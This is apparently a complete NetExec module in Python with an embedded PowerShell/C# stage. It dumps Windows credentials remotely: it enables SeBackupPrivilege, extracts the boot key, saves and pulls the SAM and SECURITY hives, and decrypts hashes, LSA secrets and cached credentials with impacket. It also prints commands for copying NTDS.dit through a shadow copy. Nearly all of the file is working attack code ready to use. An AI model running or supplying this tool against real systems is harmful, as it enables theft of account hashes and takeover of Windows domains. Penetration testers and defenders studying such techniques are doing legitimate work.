"""
Dump SAM hashes and LSA secrets via SeBackupPrivilege.

Uses WinRM/WMI command execution to run on the target where
SeBackupPrivilege is active in the local token. Enables the
privilege, extracts the boot key via P/Invoke, saves SAM and
SECURITY hives to temp files, transfers them base64-encoded,
then decrypts locally with impacket.

Works for accounts that have SeBackupPrivilege but are NOT in
the Backup Operators group.

Usage:
  nxc winrm <dc> -u user -p pass -M backup_priv
  nxc smb  <dc> -u user -p pass -M backup_priv
  nxc wmi  <dc> -u user -p pass -M backup_priv
"""
import base64
import os
import random
import string
import tempfile

from impacket.examples.secretsdump import SAMHashes, LSASecrets
from nxc.helpers.misc import CATEGORY


# PowerShell: enable SeBackupPrivilege + extract boot key + save hives via P/Invoke
# Uses RegOpenKeyExW with REG_OPTION_BACKUP_RESTORE (0x4) and RegSaveKeyExW
# so SECURITY hive can be read even though its ACL only allows SYSTEM.
# Returns lines: BK:<hex>, SAVE_SAM:<ok|err>, SAVE_SEC:<ok|err>
PS_STAGE1 = r"""
Add-Type @"
using System;using System.Runtime.InteropServices;using System.Text;
public class BP {{
    [DllImport("advapi32.dll")] public static extern bool AdjustTokenPrivileges(IntPtr h,bool d,ref TP n,int l,IntPtr p,IntPtr r);
    [DllImport("advapi32.dll")] public static extern bool OpenProcessToken(IntPtr h,int a,ref IntPtr t);
    [DllImport("advapi32.dll")] public static extern bool LookupPrivilegeValue(string s,string n,ref long l);
    [DllImport("advapi32.dll",CharSet=CharSet.Unicode)] public static extern int RegOpenKeyExW(IntPtr h,string s,int o,int sam,out IntPtr r);
    [DllImport("advapi32.dll",CharSet=CharSet.Unicode)] public static extern int RegQueryInfoKeyW(IntPtr h,StringBuilder c,ref int l,IntPtr a,IntPtr b,IntPtr d2,IntPtr e,IntPtr f,IntPtr g,IntPtr i,IntPtr j,IntPtr k);
    [DllImport("advapi32.dll",CharSet=CharSet.Unicode)] public static extern int RegSaveKeyExW(IntPtr hKey,string lpFile,IntPtr lpSec,int flags);
    [DllImport("advapi32.dll")] public static extern int RegCloseKey(IntPtr h);
    [StructLayout(LayoutKind.Sequential,Pack=1)] public struct TP {{ public int Count;public long Luid;public int Attr; }}
    public static void EnablePriv(string priv) {{
        IntPtr tok=IntPtr.Zero;
        OpenProcessToken((IntPtr)(-1),0x28,ref tok);
        TP tp=new TP();tp.Count=1;tp.Attr=2;
        LookupPrivilegeValue(null,priv,ref tp.Luid);
        AdjustTokenPrivileges(tok,false,ref tp,0,IntPtr.Zero,IntPtr.Zero);
    }}
    public static string GetClass(string path) {{
        IntPtr h=IntPtr.Zero;
        int r=RegOpenKeyExW((IntPtr)0x80000002L,path,4,0x20019,out h);
        if(r!=0) return "ERR"+r;
        StringBuilder sb=new StringBuilder(256);int len=256;
        RegQueryInfoKeyW(h,sb,ref len,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero);
        RegCloseKey(h);
        return sb.ToString();
    }}
    public static int SaveHive(string subKey,string filePath) {{
        IntPtr h=IntPtr.Zero;
        int r=RegOpenKeyExW((IntPtr)0x80000002L,subKey,4,0x20019,out h);
        if(r!=0) return r;
        r=RegSaveKeyExW(h,filePath,IntPtr.Zero,2);
        RegCloseKey(h);
        return r;
    }}
}}
"@
[BP]::EnablePriv("SeBackupPrivilege")
[BP]::EnablePriv("SeRestorePrivilege")
$bk=""
foreach($n in "JD","Skew1","GBG","Data"){{
    $bk+=[BP]::GetClass("SYSTEM\CurrentControlSet\Control\Lsa\$n")
}}
Write-Output "BK:$bk"
$r=[BP]::SaveHive("SAM","{sam_path}")
if($r -eq 0){{"SAVE_SAM:ok"}}else{{"SAVE_SAM:ERR$r"}}
$r=[BP]::SaveHive("SECURITY","{sec_path}")
if($r -eq 0){{"SAVE_SEC:ok"}}else{{"SAVE_SEC:ERR$r"}}
"""

PS_B64_READ = "[Convert]::ToBase64String([IO.File]::ReadAllBytes('{path}'))"

PS_CLEANUP = "Remove-Item '{sam_path}','{sec_path}' -Force -ErrorAction SilentlyContinue"


def _unscramble_boot_key(hex_str):
    from binascii import unhexlify
    raw = unhexlify(hex_str)
    perm = [8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7]
    return bytes(raw[p] for p in perm)


class NXCModule:
    name = "backup_priv"
    description = "Dump SAM/LSA via SeBackupPrivilege (WinRM/WMI exec, no Backup Operators group needed)"
    supported_protocols = ["smb", "wmi", "winrm"]
    opsec_safe = False
    multiple_hosts = True
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self, context=None, module_options=None):
        self.context = context
        self.module_options = module_options
        self._ran = False

    def options(self, context, module_options):
        """
        SAM       Dump SAM hashes (default: true)
        LSA       Dump LSA secrets and cached creds (default: true)
        """
        self.dump_sam = module_options.get("SAM", "true").lower() == "true"
        self.dump_lsa = module_options.get("LSA", "true").lower() == "true"

    def on_login(self, context, connection):
        pass

    def on_admin_login(self, context, connection):
        if self._ran:
            return
        self._ran = True
        self.context = context
        self.connection = connection
        self.proto = connection.__class__.__name__
        self._do_dump(context, connection)

    def _do_dump(self, context, connection):
        rand = "".join(random.choices(string.ascii_lowercase, k=6))
        sam_path = f"C:\\Windows\\Temp\\bp_{rand}_sam"
        sec_path = f"C:\\Windows\\Temp\\bp_{rand}_sec"
        tmp_dir = tempfile.mkdtemp(prefix="backup_priv_")

        # --- Stage 1: enable priv + boot key + reg save ---
        context.log.display("Enabling SeBackupPrivilege and extracting boot key...")
        ps1 = PS_STAGE1.format(sam_path=sam_path, sec_path=sec_path)
        output = self._ps(ps1)

        if not output:
            context.log.fail("No output from stage 1 — command execution failed")
            return

        boot_key = None
        sam_ok = sec_ok = False

        for line in output.splitlines():
            line = line.strip()
            if line.startswith("BK:"):
                hex_str = line[3:]
                if hex_str.startswith("ERR"):
                    context.log.fail(f"Boot key read error: {hex_str}")
                elif len(hex_str) == 32:
                    try:
                        boot_key = _unscramble_boot_key(hex_str)
                    except Exception as e:
                        context.log.fail(f"Boot key decode error: {e}")
                else:
                    context.log.fail(f"Unexpected boot key length {len(hex_str)}: {hex_str[:40]}")
            elif line.startswith("SAVE_SAM:"):
                sam_ok = line == "SAVE_SAM:ok"
                if not sam_ok:
                    context.log.fail(f"SAM save: {line[9:]}")
            elif line.startswith("SAVE_SEC:"):
                sec_ok = line == "SAVE_SEC:ok"
                if not sec_ok:
                    context.log.fail(f"SECURITY save: {line[9:]}")

        if not boot_key:
            context.log.fail("Could not extract boot key")
            self._cleanup_ps(sam_path, sec_path)
            return

        from binascii import hexlify
        context.log.success(f"Boot key: 0x{hexlify(boot_key).decode()}")

        # --- Stage 2: transfer hives ---
        local_sam = local_sec = None

        if sam_ok:
            context.log.display("Transferring SAM hive...")
            data = self._transfer_b64(sam_path)
            if data:
                local_sam = os.path.join(tmp_dir, "SAM")
                with open(local_sam, "wb") as f:
                    f.write(data)
                context.log.success(f"SAM: {len(data)} bytes")
            else:
                context.log.fail("SAM transfer failed")

        if sec_ok:
            context.log.display("Transferring SECURITY hive...")
            data = self._transfer_b64(sec_path)
            if data:
                local_sec = os.path.join(tmp_dir, "SECURITY")
                with open(local_sec, "wb") as f:
                    f.write(data)
                context.log.success(f"SECURITY: {len(data)} bytes")
            else:
                context.log.fail("SECURITY transfer failed")

        # --- Stage 3: dump secrets locally ---
        if local_sam and self.dump_sam:
            context.log.display("Dumping SAM hashes...")
            try:
                sam = SAMHashes(
                    local_sam, boot_key, isRemote=False,
                    perSecretCallback=lambda s: context.log.highlight(s),
                )
                sam.dump()
                sam.finish()
            except Exception as e:
                context.log.fail(f"SAM dump error: {e}")

        if local_sec and self.dump_lsa:
            context.log.display("Dumping LSA secrets & cached creds...")
            try:
                lsa = LSASecrets(
                    local_sec, boot_key, None, isRemote=False,
                    perSecretCallback=lambda secret_type, secret: context.log.highlight(secret),
                )
                lsa.dumpCachedHashes()
                lsa.dumpSecrets()
                lsa.finish()
            except Exception as e:
                context.log.fail(f"LSA dump error: {e}")

        # --- Cleanup ---
        self._cleanup_ps(sam_path, sec_path)

        # --- NTDS guidance ---
        context.log.display("")
        context.log.display("[*] For NTDS.dit (full domain hashes) from Evil-WinRM:")
        context.log.display("      $s=(Get-WmiObject Win32_ShadowCopy -List).Create('C:\\','ClientAccessible')")
        context.log.display("      $p=(Get-WmiObject Win32_ShadowCopy|?{$_.ID -eq $s.ShadowID}).DeviceObject+'\\'")
        context.log.display("      robocopy /B \"$p\\Windows\\NTDS\" . ntds.dit")
        context.log.display("      reg save HKLM\\SYSTEM sys.bak")
        context.log.display("      download ntds.dit ; download sys.bak")
        context.log.display("      secretsdump.py -ntds ntds.dit -system sys.bak LOCAL")

    def _ps(self, command):
        """Execute PowerShell and return output string."""
        try:
            if self.proto == "wmi":
                return self.connection.execute_psh(command, True) or ""
            elif self.proto == "winrm":
                return self.connection.ps_execute(command, True) or ""
            else:
                return self.connection.execute(command, True) or ""
        except Exception as e:
            self.context.log.debug(f"PS exec error: {e}")
            return ""

    def _transfer_b64(self, remote_path):
        """Download a remote file via base64 encoding over command output."""
        ps = PS_B64_READ.format(path=remote_path)
        b64 = self._ps(ps)
        if not b64 or not b64.strip():
            return None
        try:
            return base64.b64decode(b64.strip())
        except Exception as e:
            self.context.log.debug(f"Base64 decode error: {e}")
            return None

    def _cleanup_ps(self, sam_path, sec_path):
        """Delete temp files from target using PowerShell."""
        try:
            self._ps(PS_CLEANUP.format(sam_path=sam_path, sec_path=sec_path))
        except Exception:
            pass
